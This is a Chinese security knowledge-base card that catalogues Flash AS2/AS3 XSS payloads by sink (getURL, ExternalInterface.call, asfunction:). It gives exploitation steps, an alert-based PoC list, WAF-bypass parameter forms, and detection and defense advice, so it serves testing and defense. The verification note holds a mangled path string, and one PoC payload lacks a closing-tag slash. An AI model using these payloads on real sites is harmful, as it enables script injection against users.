---
id: web-generic-xss-flash-as2-as3-geturl-externalinterface-asfunction-payloads
title: 'Flash/AS2-AS3 XSS 分 sink payload：getURL/navigateToURL 的 javascript: 与 data: URI、ExternalInterface.call 引号闭合逃逸、asfunction: HTML 注入'
type: scenario
domain: web
path: web/generic/xss
technique: flash-as2-as3-geturl-externalinterface-asfunction-payloads
tags:
- xss
- flash
- swf
- payload-construction
- actionscript
- externalinterface
- asfunction
- javascript-uri
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1393
  verified_at: '2026-12-19T20:26:59+08:00'
  notes: 已对照原文核对：getURL\navigateToURL的javascript;C:\Program Files\Git\javascript;\\adobe.com%0aalert(1)\data;text\html及base64、fscommand\.watch\ExternalInterface.call各引号括号逃逸串、asfunction;与img javascript;、WAF绕过参数写法与报错触发串均原文原样列出；原文无受影响版本未填；部分WAF绕过写法原文未解释，置信度medium合理；未实测；dedup仅related案例卡与通用JS-URI类卡不同因此保留
url: /docs/web/generic/xss/web-generic-xss-flash-as2-as3-geturl-externalinterface-asfunction-payloads/
draft: false
kb_aliases:
- javascript://adobe.com%0aalert(1)
- flash ExternalInterface.call payload
- 'asfunction:getURL,javascript:'
- Flash XSS payload 集
- getURL javascript 伪协议
- fscommand watch AS2 XSS
---

## 一句话结论

不同 Flash sink 有对应的固定 payload 形态：AS2 `getURL()` / AS3 `navigateToURL()` 用 `javascript:alert(1)`、`javascript://adobe.com%0aalert(1)`（`//` 注释后 `%0a` 换行再生效）或 `data:text/html,<script>alert(1)</script>` 及其 base64 变体；`fscommand`、AS2 `.watch`、AS3 `ExternalInterface.call`（以及 PHP `preg_replace /e` 这类把参数拼进 JS 的场景）用闭合引号/括号的 JavaScript 逃逸串（如 `\"))-alert(1)}catch(e){}//`、`');alert(document.domain);`、`"%5D);}catch(e){}if(!self.a)self.a=!alert(document.domain);//`）；HTML 注入用 `asfunction:` 伪协议（`<a href=asfunction:getURL,javascript:alert(1)>`）或 `<img src='javascript:alert(1)//.swf'>`。

## 原理

- **getURL / navigateToURL（AS2/AS3 导航 sink）**：传入的 URL 交给浏览器/播放器打开。`javascript:` URI 在页面上下文执行 JS；`javascript://adobe.com%0aalert(1)` 中 `//adobe.com` 被 JS 当注释、URL 解码出的 `%0a` 换行后再执行 `alert(1)`（用于绕过只查 `javascript:` 后紧跟代码的黑名单）；`data:text/html,<script>alert(1)</script>` 与其 base64 形式（`data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==`）把内容当 HTML 文档载入并执行脚本。
- **ExternalInterface.call 的语法注入**：`ExternalInterface.call(fn, args...)` 会把参数序列化拼成 `fn("arg")` 形式的 JS 调用并在宿主页面执行。参数可控时，用引号/括号/反斜杠闭合字符串并逃出函数调用：`\"))-alert(1)}catch(e){}//`、`\"))} catch(e) {alert(1);}//`、`\');alert(document.domain);`、`\"));throw_error()}catch(e){alert(document.domain))}//`、`\");function%20someFunction(a){}prompt(1)//`、`"%5D);}catch(e){}if(!self.a)self.a=!alert(document.domain);//`；`alert\`0\`` 用反引号标签模板绕过圆括号过滤。`flash.external.ExternalInterface.call("alert", '1')` 是其直接调用形态（对应 PHP `preg_replace /e` 一类把参数拼进 JS 的问题）。
- **fscommand / AS2 .watch**：AS2 的 `fscommand` 与对象 `watch` 回调也可作为把可控值送进上述 JS 上下文的通道。
- **HTML 注入（asfunction: 与伪协议 src）**：AS2 的 `asfunction:` 协议——`<a href=asfunction:getURL,javascript:alert(1)>` 点击时调用 `getURL("javascript:alert(1)")`；`<a href=asfunction:System.Security.allowDomain,www.example.com>` 调 `allowDomain` 放开跨域；`<img src='javascript:alert(1)//.swf'>` 把 `javascript:` 放进 img 的 src。
- **触发错误**：`xxx"'(){}\"\'(){}\\'\\"(){}xxx` 这类杂糅引号括号的串可用于触发 SWF 异常路径，配合错误输出观察。
- **边界**：需 SWF 的 sink 可控且拼接上下文匹配（哪种引号、是否在函数调用内、是否被转义）；Flash 已停止支持，仅在遗留环境/旧播放器有效；`ExternalInterface` 需 `allowscriptaccess` 允许脚本交互。

## 触发条件

- SWF 存在可控参数（URL/FlashVars）流入 `getURL`/`navigateToURL`/`ExternalInterface.call`/`htmlText` 等 sink。
- 旧环境可运行 Flash Player（浏览器插件或 projector）；`allowscriptaccess` 允许脚本交互。
- 页面 CSP 未阻断 `javascript:`/`data:`；payload 形态与 sink 的拼接方式匹配。

## 利用步骤

1. 确定 SWF 的 sink 与可控参数（反编译 SWF 搜危险方法名与 flashvars 来源）。
2. 若 sink 是 `getURL`/`navigateToURL`：依次试 `javascript:alert(1)`、`javascript://adobe.com%0aalert(1)`、`data:text/html,<script>alert(1)</script>`、base64 版。
3. 若 sink 是 `ExternalInterface.call`（或拼接 JS 的字符串）：按目标拼接形态选逃逸 payload（闭合 `"`/`'`/`)` 后 `-alert(1)`、用 `catch(e){}` 兜住语法、`//` 注释尾巴）。
4. 若 sink 是 HTML 注入：用 `asfunction:` 链接或 `<img src='javascript:alert(1)//.swf'>`。
5. 用 debug 播放器 trace / 页面弹窗验证；被过滤时尝试文中列出的 WAF 绕过与混淆写法。

## PoC

```text
# getURL / navigateToURL
javascript:alert(1)
javascript://adobe.com%0aalert(1)
data:text/html,<script>alert(1)<script>
data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==

# fscommand / .watch / ExternalInterface.call
alert`0`
%#jsinitfunctio%gn=alert%601%60
\"))-alert(1)}catch(e){}//
\"))} catch(e) {alert(1);}//
\');alert(document.domain);
\"));throw_error()}catch(e){alert(document.domain))}//
\");function%20someFunction(a){}prompt(1)//
"%5D);}catch(e){}if(!self.a)self.a=!alert(document.domain);//
flash.external.ExternalInterface.call("alert", '1');

# HTML 注入
<img src='javascript:alert(1)//.swf'>
<a href=asfunction:System.Security.allowDomain,www.example.com>
<a href=asfunction:getURL,javascript:alert(1)>
```

## 变体与关联

- 变体（WAF 绕过参数写法，文中原样列出）：`param1=value1`、`pa%Xram1=val%Yue1`、`pa%=ram1=val%#ue1`、`pa%AXram1=val%B#ue1`、`File.swf?%#param1=value1&p2=v2`、`%#jsinitfunctio%gn=alert%601%60`；报错触发串 `xxx"'(){}\"\'(){}\\'\\"(){}xxx`。
- 关联：[[web-generic-xss-flash-swf-parameter-injection]]（sIFR getURL 与 ZeroClipboard ExternalInterface 注入的完整案例）、[[web-generic-xss-flash-swf-jpexs-sink-regex-flashvars-trace]]（用 JPEXS + sink 正则 + flashvars 跟踪找到 sink 与参数的方法）、[[web-generic-xss-filter-bypass-encoding-obfuscation]]（通用黑名单绕过）。
- 边界：payload 依赖 sink 的拼接上下文（是否在 `fn("...")` 内、有无转义），需逐个试；现代浏览器/新版播放器不再支持 Flash。

## 检测与防御

- **防御**：SWF 参数白名单校验，禁止参数进入 `getURL`/`navigateToURL`/`ExternalInterface.call`/`htmlText`；设 `allowscriptaccess=sameDomain`/`never`；CSP 阻止 `javascript:`/`data:`；移除 Flash 组件。
- **检测**：网页/日志中 FlashVars 或查询参数出现 `javascript:`（尤其带 `%0a` 形式）、`data:text/html`、`asfunction:`、引号括号异常组合；`preg_replace` 等 ` /e ` 修饰符的使用。
- **审计**：反编译 SWF 检查 sink 清单（见关联卡）。
